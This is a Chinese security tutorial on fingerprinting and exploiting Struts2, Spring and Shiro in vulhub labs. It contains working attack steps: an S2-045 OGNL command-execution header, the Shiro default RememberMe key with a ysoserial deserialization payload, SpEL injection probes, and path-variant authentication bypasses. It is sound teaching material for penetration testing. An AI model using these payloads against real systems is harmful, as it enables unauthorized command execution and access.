框架
========================================

本节导学
----------------------------------------
学完这一节，你能从一个 Cookie 或一个报错页判断目标用的是 Struts2、Spring 还是 Shiro，能说清"参数是何时被当成表达式求值的"，并能在本地靶场上复现一次框架级 RCE。
前置知识：Servlet 生命周期、OGNL 与反射（见 ``language/java/basic``）、HTTP 请求头与 Cookie 的基本操作。
工作中它出现在：打点阶段识别技术栈、判断某个框架 CVE 是否适配、以及给开发解释"为什么一个参数名就能执行命令"。

原理
----------------------------------------
框架的作用是替开发者做"自动化"：自动把请求参数绑到对象、自动解析表达式、自动选视图、自动管会话。每一个"自动"动作，都要把外部字符串解释成某种语义——这就是漏洞的来源。类比自动翻译机：你给它一句外文，它按语法树解析；如果它允许"嵌套指令"，你就能让它在翻译的同时执行你的指令。

以 Struts2 为例，因果链是这样的：请求进入过滤器链 → ``FilterDispatcher`` 问 ``ActionMapper`` 该调哪个 Action → 找到 Action 后创建 ``ActionInvocation`` → 参数名被当作 OGNL 表达式求值 → 参数名可控就等于表达式可控 → ``%{...}`` 里的内容被执行。

分类与判断
----------------------------------------
按入口层分，判据是"谁在解析"。
- Servlet 层：容器把请求交给你的类，漏洞取决于你的代码
- MVC 层：Struts2 的参数名走 OGNL，Spring MVC 的参数绑定走类型转换与 SpEL
- 鉴权层：Shiro 的过滤器链与路径匹配，漏洞多在"匹配规则不一致"
- 会话层：客户端 Session（如 Flask）或被序列化的 Session，漏洞在"可伪造/可反序列化"

按 CVE 类型分，判据是报错与响应特征。
- 表达式注入：改一个参数或请求头就能回显命令结果
- 反序列化：Cookie 或协议字段里带二进制流，报错堆栈出现 gadget 类名
- 鉴权绕过：路径变形后返回 200 而不是 302
- 文件上传/写入：上传后路径可访问且被解析

Servlet 的骨架
----------------------------------------
生命周期：客户端请求该 Servlet → 加载类到内存 → 实例化并调用 ``init()`` → 按请求方法调用 ``service()``\ （内部转 ``doGet()`` / ``doPost()``）→ 容器销毁时调用 ``destroy()``。
- ``init()``：整个生命周期只执行一次，在服务器装入 Servlet 时执行
- ``service()``：核心方法，每次请求都会被调用，参数是 ``ServletRequest`` 与 ``ServletResponse``

这决定了内存马的挂载点：Servlet、Filter、Listener 三者都在容器的注册表里，能改注册表就能持久化。

Struts2 的请求流程
----------------------------------------
- 客户端把请求发给容器
- 请求经过一系列过滤器
- ``FilterDispatcher`` 调用 ``ActionMapper`` 决定是否调用某个 Action
- 确定后把请求交给 ``ActionProxy``
- ``ActionProxy`` 通过 Configuration Manager 查 ``struts.xml`` 找到对应 Action 类
- 创建 ``ActionInvocation``，回调 Action 的 ``execute``
- 执行完按返回字符串找 result，通过 ``HttpServletResponse`` 返回

Spring 的请求流程
----------------------------------------
- 用户发送请求给服务器
- ``DispatcherServlet`` 接手
- 用 ``HandlerMapping`` 检查 URL 是否有对应 Controller，有则执行
- Controller 返回字符串时，``ViewResolver`` 把它转成视图对象
- ``DispatcherServlet`` 把视图数据输出给服务器，服务器返回客户端

历史 CVE 速记
----------------------------------------
- Struts2：CVE-2016-3081（S2-032）、CVE-2016-3687（S2-033）、CVE-2016-4438（S2-037）、CVE-2017-5638、CVE-2017-9805、CVE-2017-12611（S2-053）、CVE-2018-11776
- Spring：CVE-2018-1270（WebSocket RCE，5.0-5.0.5 与 4.3-4.3.15）、CVE-2018-1273（Spring Data Commons RCE）、CVE-2017-8046（Spring Data REST RCE）、CVE-2017-4971（Web Flow RCE）
- Shiro：CVE-2020-13933（< 1.6.0 认证绕过）、CVE-2020-11989（SHIRO-782，< 1.5.3）、CVE-2020-1957（SHIRO-682，< 1.5.2）、CVE-2019-12422（SHIRO-721，Padding Oracle）、CVE-2016-4437（SHIRO-550，默认密钥反序列化）、CVE-2014-0074（SHIRO-460）

Shiro 的两个关键细节
----------------------------------------
- CVE-2016-4437：1.2.5 之前 ``org.apache.shiro.mgt.AbstractRememberMeManager`` 内置 AES 默认密钥 ``kPH+bIxk5D2deZiIxcaaaA==``，开启 RememberMe 后攻击者可构造序列化数据直接执行命令
- CVE-2019-12422：1.4.2 之前默认用 ``AES/CBC/PKCS5Padding``，即使密钥未知也能用 Padding Oracle 爆破出明文
- 认证绕过类（13933 / 11989 / 1957）的共同根因是 Shiro 拦截器与 Web 框架对 ``requestURI`` 的规范化结果不一致

前置知识速查
----------------------------------------
- Shiro 指纹：请求带 ``rememberMe=`` 时响应出现 ``Set-Cookie: rememberMe=deleteMe``
- Struts2 指纹：``.action`` 后缀、``struts.token``、报错页里出现 ``ognl``
- Spring 指纹：``/actuator``、``/env``、报错页的 ``Whitelabel Error Page``
- OGNL 求值：参数名写成 ``%{1+1}``，被求值说明表达式进了解析器
- 路径变形：``/admin/..;/`` 、``/admin/%2e%2e;/`` 常用于绕过滤器

环境准备
----------------------------------------
- vulhub 起 struts2 S2-045、Spring CVE-2022-22947、Shiro 1.2.4 三套环境，端口统一用 PORT 占位
- 一个本地 Burp 或 mitmproxy，用来改请求头与 Cookie
- ysoserial 与 shiro 反序列化工具，只在实验网段运行
- 一个字典，用于默认密钥与路径枚举

第一步：先把技术栈定下来
----------------------------------------
::

    curl -sI http://TARGET:PORT/
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:PORT/actuator
    curl -s -b 'rememberMe=1' -D - -o /dev/null http://TARGET:PORT/ | grep -i rememberme

应看到：``Server`` 或报错页给出容器信息；``/actuator`` 返回 200 说明 Spring Boot 且端点未收敛；响应头出现 ``rememberMe=deleteMe`` 说明 Shiro 在工作。

第二步：Shiro 的密钥与载荷
----------------------------------------
::

    # 1) 确认 RememberMe 生效
    curl -s -b 'rememberMe=abc' -D - -o /dev/null http://TARGET:PORT/ | grep -i set-cookie

    # 2) 用字典爆默认密钥（工具输出命中即为可用密钥）
    python3 shiro_tool.py check --url http://TARGET:PORT/ --wordlist WORDLIST

    # 3) 生成 payload 并做 AES-CBC 加密后放入 Cookie
    java -jar ysoserial.jar CommonsBeanutils1 "id" > payload.bin

应看到：第一步返回 ``rememberMe=deleteMe``；第二步命中 ``kPH+bIxk5D2deZiIxcaaaA==`` 一类默认密钥；第三步把密文放进 Cookie 后，响应里出现命令回显或在监听端收到 DNS 查询。

第三步：Struts2 的表达式入口
----------------------------------------
::

    # S2-045：把 OGNL 塞进 Content-Type
    curl -s "http://TARGET:PORT/" \
      -H "Content-Type: %{(#_='multipart/form-data').(#cmd='id').(#p=new java.lang.ProcessBuilder(#cmd)).(#p.start())}" \
      -H 'Content-Length: 0'

应看到：响应体里出现命令输出，或至少出现与 OGNL 相关的异常。前者说明表达式被执行，后者说明入口存在但语法需要按版本调整。

第四步：Spring 的表达式与端点
----------------------------------------
::

    # 1) 端点是否外露
    curl -s http://TARGET:PORT/actuator/env | head

    # 2) SpEL 注入点：参数被拼进表达式时，先做算术验证
    curl -s "http://TARGET:PORT/api/eval?expr=7*7"

    # 3) 再尝试读取系统属性
    curl -s "http://TARGET:PORT/api/eval?expr=T(java.lang.System).getProperty('java.version')"

应看到：``/actuator/env`` 返回 JSON 说明端点未收敛；``7*7`` 返回 49 说明表达式被求值；第三步返回版本号说明能调任意静态方法。

第五步：鉴权绕过的验证
----------------------------------------
::

    # 对照：正常访问被拦，变形后被放行
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:PORT/admin/
    curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET:PORT/admin/..;/'
    curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET:PORT/;/admin/'

应看到：第一行 302 或 401，后两行 200。差异就是结论：拦截器与路由对路径的理解不一致。

验证与判读
----------------------------------------
- 成功：命令回显、DNS 回连、或未授权页面返回 200，三者都是硬证据
- 只有报错：说明入口存在但载荷不适配版本，先核对版本再改语法
- 有指纹无回显：可能是 WAF 或出网限制，改用回连或时间盲注
- 失败时先查三件事：框架版本、拦截器配置、请求是否被前置代理改写

常见坑
----------------------------------------
- 现象：``rememberMe`` 一直返回 deleteMe。原因：Cookie 格式或密钥不对，先确认加密方式。
- 现象：OGNL 载荷报语法错。原因：版本差异导致关键字被禁用，需要换绕过写法。
- 现象：``/actuator`` 404。原因：端点被收敛或路径前缀被改，改用报错页判断。
- 现象：路径变形无效。原因：前置 Nginx 已做规范化，绕过点要在它之后。
- 现象：本地成功线上 403。原因：线上 WAF 拦了 ``%{``、``${`` 一类特征。

练习
----------------------------------------
1. 用三条请求分别判断目标是否为 Shiro、Spring Boot、Struts2，写出依据
2. 在 vulhub 的 Shiro 1.2.4 上完成一次 RememberMe 反序列化，记录密钥与载荷
3. 把 S2-045 的 OGNL 换成只做 DNS 查询的版本，说明它证明了什么
4. 对同一路径写四种变体（分号、编码、斜杠、大小写），记录鉴权结论
5. 组合题：目标是 Spring Boot 且 actuator 已收敛，设计一条从业务参数切入的 SpEL 验证路径

小结
----------------------------------------
原理：框架把外部字符串解释成表达式、对象或会话，解释的每一步都是执行机会。
判据：指纹定框架、版本定 CVE、回显或回连定成败。
动作：先指纹，再按入口层（Session / 参数 / 路径）选一条路，最后用最小载荷验证。

参考链接
----------------------------------------
- `Apache Struts 安全公告 <https://struts.apache.org/security/>`_
- `Spring Security 公告 <https://spring.io/security>`_
- `Apache Shiro 安全报告 <https://shiro.apache.org/security-reports.html>`_
- `vulhub <https://github.com/vulhub/vulhub>`_
